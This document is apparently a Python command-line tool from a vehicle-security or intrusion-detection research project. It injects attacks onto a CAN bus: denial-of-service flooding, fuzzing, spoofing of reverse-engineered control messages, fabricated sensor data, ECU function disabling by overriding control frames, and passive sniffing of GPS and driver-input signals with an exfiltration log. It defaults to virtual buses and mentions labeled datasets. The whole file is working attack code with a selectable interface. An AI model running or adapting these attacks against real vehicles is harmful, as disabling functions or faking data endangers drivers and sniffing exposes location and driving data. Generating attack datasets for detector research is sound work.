import argparse
import can
import json
import sys
import time
import random

import cantools

from attacks.reverse_engineering import FEATURE_CAN_ID_PAYLOAD_MAPPER
from attacks.fake_data_payloads import FAKE_DATA_PAYLOADS
from attacks.ecu_disabling import ECU_DISABLE_TARGETS
from attacks.sniffing import SENSITIVE_MESSAGES, CATEGORY_ORDER
from can_network import VCAN_CHANNEL, VCAN_ATTACKER_CHANNEL, CAN_INTERFACE

# ---------------------------------------------------------------------------
# Live status display
# ---------------------------------------------------------------------------

_RESET  = "\033[0m"
_RED    = "\033[91m"
_GREEN  = "\033[92m"
_YELLOW = "\033[93m"
_CYAN   = "\033[96m"
_DIM    = "\033[2m"
_SEP    = _DIM + "\u2500" * 44 + _RESET

_status_lines = 0


def _print_status(attack_type: str, feature: str, sent: int, rate: float, last_msg: can.Message):
    global _status_lines
    data_str = " ".join(f"{b:02X}" for b in last_msg.data)
    lines = [
        _SEP,
        f"Attack type : {_RED}{attack_type}{_RESET}",
        f"Feature     : {_YELLOW}{feature}{_RESET}",
        f"Sent        : {_CYAN}{sent}{_RESET}",
        f"Rate        : {_CYAN}{rate:.2f} msg/s{_RESET}",
        f"Last msg    : ID={_CYAN}0x{last_msg.arbitration_id:03X}{_RESET}"
        f"  DLC={last_msg.dlc}"
        f"  DATA={_CYAN}{data_str}{_RESET}",
        _SEP,
    ]
    if _status_lines > 0:
        sys.stdout.write(f"\033[{_status_lines}A")
        for _ in range(_status_lines):
            sys.stdout.write("\033[2K\n")
        sys.stdout.write(f"\033[{_status_lines}A")
    sys.stdout.write("\n".join(lines) + "\n")
    sys.stdout.flush()
    _status_lines = len(lines)


# ---------------------------------------------------------------------------
# Attack functions
# ---------------------------------------------------------------------------

def denial_of_service_func(bus, period: float):
    """Flood the CAN bus with high-priority empty frames at the given period."""
    sent = 0
    t0 = time.monotonic()
    while True:
        msg = can.Message(arbitration_id=0x000, data=[0x00, 0x00, 0x00, 0x00, 0x00, 0x00], is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Denial of Service", "0x000", sent, sent / elapsed, msg)
        time.sleep(period)


def fuzzy_attack_func(bus):
    """Send random known-valid CAN messages at random intervals."""
    known_attacks = list(FEATURE_CAN_ID_PAYLOAD_MAPPER.keys())
    sent = 0
    t0 = time.monotonic()
    while True:
        sleep_time = random.uniform(0.5, 1.0)
        attack = random.choice(known_attacks)
        feature = FEATURE_CAN_ID_PAYLOAD_MAPPER[attack]
        msg = can.Message(arbitration_id=feature['id'], data=feature['payload'], is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Fuzzy", attack, sent, sent / elapsed, msg)
        time.sleep(sleep_time)


def spoofing_attacks_func(bus, feature: str, period: float):
    """Continuously inject a spoofed CAN message for the given feature."""
    selected_feature = FEATURE_CAN_ID_PAYLOAD_MAPPER[feature]
    sent = 0
    t0 = time.monotonic()
    while True:
        msg = can.Message(arbitration_id=selected_feature['id'], data=selected_feature['payload'], is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Spoofing", feature, sent, sent / elapsed, msg)
        time.sleep(period)


def fake_data_func(bus, target: str, period: float, random_payload: bool = False):
    """Fake Data Fabrication attack (Integrity — I1).

    Injects frames that carry a *legitimate* CAN ID (reverse-engineered in
    ``attacks/reverse_engineering.py``) but a *fabricated* payload, deceiving the
    receiving ECU into acting on false information while the frame still looks valid
    on the wire.

    - ``target`` None  -> rotate across every feature in FAKE_DATA_PAYLOADS.
    - ``target`` set   -> fabricate data only for that feature's CAN ID.
    - ``random_payload`` True -> replace the payload with random bytes (matching the
      legitimate DLC) instead of the curated fabricated values.
    """
    if target is not None and target not in FEATURE_CAN_ID_PAYLOAD_MAPPER:
        raise ValueError(
            f"Unknown fake-data target '{target}'. "
            f"Choose from {sorted(FEATURE_CAN_ID_PAYLOAD_MAPPER.keys())}."
        )

    rotation = [target] if target is not None else list(FAKE_DATA_PAYLOADS.keys())
    counters = {feature: 0 for feature in rotation}

    sent = 0
    rot_idx = 0
    t0 = time.monotonic()
    while True:
        feature = rotation[rot_idx % len(rotation)]
        rot_idx += 1

        legit = FEATURE_CAN_ID_PAYLOAD_MAPPER[feature]
        arbitration_id = legit["id"]
        dlc = len(legit["payload"])
        curated = FAKE_DATA_PAYLOADS.get(feature)

        if random_payload or not curated:
            payload = [random.randint(0x00, 0xFF) for _ in range(dlc)]
        else:
            payload = curated[counters[feature] % len(curated)]
        counters[feature] += 1

        msg = can.Message(arbitration_id=arbitration_id, data=payload, is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("Fake Data Fabrication", feature, sent, sent / elapsed, msg)
        time.sleep(period)


def ecu_disabling_func(bus, target: str, period: float):
    """ECU Functionality Disabling attack (Availability — A1).

    Holds a single ECU function in a neutral / off state by injecting a legitimate
    control message faster than its DBC cycle time. Each legitimate update is
    overwritten before it can take effect, so the targeted capability becomes
    unavailable to the driver while the rest of the bus keeps operating.
    """
    if target not in ECU_DISABLE_TARGETS:
        raise ValueError(
            f"Unknown ECU-disabling target '{target}'. "
            f"Choose from {sorted(ECU_DISABLE_TARGETS.keys())}."
        )

    spec = ECU_DISABLE_TARGETS[target]
    arbitration_id = spec["id"]
    payload = spec["payload"]
    label = f"{target} ({spec['description']})"

    sent = 0
    t0 = time.monotonic()
    while True:
        msg = can.Message(arbitration_id=arbitration_id, data=payload, is_extended_id=False)
        bus.send(msg)
        sent += 1
        elapsed = time.monotonic() - t0 or 1e-9
        _print_status("ECU Functionality Disabling", label, sent, sent / elapsed, msg)
        time.sleep(period)


def _print_sniff_status(db, decoded: dict, received: int, sensitive: int, log_path):
    """Render the live panel of sniffed sensitive signals (confidentiality attack)."""
    global _status_lines
    lines = [
        _SEP,
        f"Attack type : {_RED}Sensitive Information Sniffing{_RESET}  {_DIM}(passive){_RESET}",
        f"Frames seen : {_CYAN}{received}{_RESET}   "
        f"Sensitive   : {_CYAN}{sensitive}{_RESET}",
    ]
    if log_path is not None:
        lines.append(f"Exfil log   : {_YELLOW}{log_path}{_RESET}")

    for category in CATEGORY_ORDER:
        names = [n for n, meta in SENSITIVE_MESSAGES.items()
                 if meta["category"] == category and n in decoded]
        if not names:
            continue
        lines.append(f"{_YELLOW}{category.upper()}{_RESET}")
        for name in names:
            label = SENSITIVE_MESSAGES[name]["label"]
            values = decoded[name]
            value_str = ", ".join(f"{k}={_GREEN}{_fmt_value(v)}{_RESET}" for k, v in values.items())
            lines.append(f"  {_DIM}{label}{_RESET}: {value_str}")
    lines.append(_SEP)

    if _status_lines > 0:
        sys.stdout.write(f"\033[{_status_lines}A")
        for _ in range(_status_lines):
            sys.stdout.write("\033[2K\n")
        sys.stdout.write(f"\033[{_status_lines}A")
    sys.stdout.write("\n".join(lines) + "\n")
    sys.stdout.flush()
    _status_lines = len(lines)


def _fmt_value(value):
    """Compact formatting for decoded signal values (floats get 4 decimals)."""
    if isinstance(value, float):
        return f"{value:.4f}"
    return str(value)


def sniffing_func(bus, dbc_path: str, log_path=None):
    """Sensitive Information Sniffing attack (Confidentiality — C3).

    Passively listens to the bus and decodes every frame whose message is flagged as
    sensitive in ``attacks/sniffing.py`` using the public DBC schema, reconstructing
    privacy- and safety-sensitive data (GPS position, dynamics, driver inputs).
    No frame is ever transmitted. When ``log_path`` is given, each decoded reading is
    appended as a JSON line to simulate data exfiltration.
    """
    db = cantools.database.load_file(dbc_path)
    sensitive_ids = {}
    for name in SENSITIVE_MESSAGES:
        try:
            sensitive_ids[db.get_message_by_name(name).frame_id] = name
        except KeyError:
            continue  # message not present in this DBC — skip it

    decoded = {}
    received = 0
    sensitive = 0
    log_file = open(log_path, "a", encoding="utf-8") if log_path else None
    try:
        while True:
            msg = bus.recv(timeout=0.5)
            if msg is None:
                continue
            received += 1
            name = sensitive_ids.get(msg.arbitration_id)
            if name is None:
                continue
            try:
                values = db.decode_message(msg.arbitration_id, msg.data)
            except Exception:
                continue
            sensitive += 1
            decoded[name] = values
            if log_file is not None:
                record = {
                    "timestamp": msg.timestamp,
                    "message": name,
                    "arbitration_id": f"0x{msg.arbitration_id:03X}",
                    "signals": {k: _fmt_value(v) for k, v in values.items()},
                }
                log_file.write(json.dumps(record) + "\n")
                log_file.flush()
            _print_sniff_status(db, decoded, received, sensitive, log_path)
    finally:
        if log_file is not None:
            log_file.close()


def main():
    print("CAN network attacks CLI")
    spoofing_attacks = list(FEATURE_CAN_ID_PAYLOAD_MAPPER.keys())
    other_attacks = ["fuzzy", "denial_of_service", "fake_data", "ecu_disabling", "sniffing"]
    available_features = [*spoofing_attacks, *other_attacks]

    # Passive attacks only listen; they read the victim bus (vcan0) by default.
    passive_attacks = {"sniffing"}

    parser = argparse.ArgumentParser(
        description="Perform CAN network attacks.",
        epilog="Attacker frames are sent on vcan1 (default), which bridges to vcan0 via vxcan/can-gw so candump marks them as 'R' (received) for labeled datasets. "
               "The passive 'sniffing' attack instead listens on vcan0 by default.",
    )
    parser.add_argument("--feature", choices=available_features, help="Feature/attack to run")
    parser.add_argument("--period", type=float, default=0.1, help="Period between messages in seconds")
    parser.add_argument("--vcan", default=VCAN_ATTACKER_CHANNEL, help=f"CAN interface for the attacker bus (default: {VCAN_ATTACKER_CHANNEL})")
    parser.add_argument("--target", default=None,
                        help="Target for 'fake_data' (a reverse-engineered feature; omit to rotate across all) "
                             f"or 'ecu_disabling' (one of {sorted(ECU_DISABLE_TARGETS.keys())}).")
    parser.add_argument("--random-payload", action="store_true",
                        help="fake_data only: fabricate the payload with random bytes instead of the curated values.")
    parser.add_argument("--dbc", default="data/carla.dbc",
                        help="sniffing only: path to the DBC used to decode sensitive frames (default: data/carla.dbc).")
    parser.add_argument("--log-file", default=None,
                        help="sniffing only: append decoded sensitive readings as JSON lines to this file (exfiltration demo).")

    args = parser.parse_args()
    if not args.feature:
        print("No feature specified. Use --feature to select a feature.")
        return
    if args.feature not in available_features:
        print(f"Feature '{args.feature}' is not available. Choose from {available_features}.")
        return

    # Passive attacks must read the victim bus (vcan0); the injection attacks transmit
    # on the attacker bus (vcan1) by default.
    channel = args.vcan
    if args.feature in passive_attacks and args.vcan == VCAN_ATTACKER_CHANNEL:
        channel = VCAN_CHANNEL
    bus = can.interface.Bus(channel=channel, interface=CAN_INTERFACE)

    try:
        if args.feature == "fuzzy":
            print(f"Starting fuzzy attack…\n")
            fuzzy_attack_func(bus)
        elif args.feature == "denial_of_service":
            print(f"Starting denial-of-service attack (period={args.period}s)…\n")
            denial_of_service_func(bus, args.period)
        elif args.feature == "fake_data":
            scope = args.target if args.target else "all reverse-engineered features"
            print(f"Starting fake data fabrication attack on {scope} (period={args.period}s)…\n")
            fake_data_func(bus, args.target, args.period, args.random_payload)
        elif args.feature == "ecu_disabling":
            if not args.target:
                print(f"--target is required for ecu_disabling. Choose from {sorted(ECU_DISABLE_TARGETS.keys())}.")
                return
            print(f"Starting ECU functionality disabling attack on '{args.target}' (period={args.period}s)…\n")
            ecu_disabling_func(bus, args.target, args.period)
        elif args.feature == "sniffing":
            print(f"Starting sensitive information sniffing on '{channel}' (passive)…\n")
            sniffing_func(bus, args.dbc, args.log_file)
        else:
            print(f"Starting spoofing attack on '{args.feature}' (period={args.period}s)…\n")
            spoofing_attacks_func(bus, args.feature, args.period)
    except KeyboardInterrupt:
        print("\nAttack stopped by user.")
    except Exception as e:
        print(f"An error occurred: {e}")

if __name__ == "__main__":
    main()
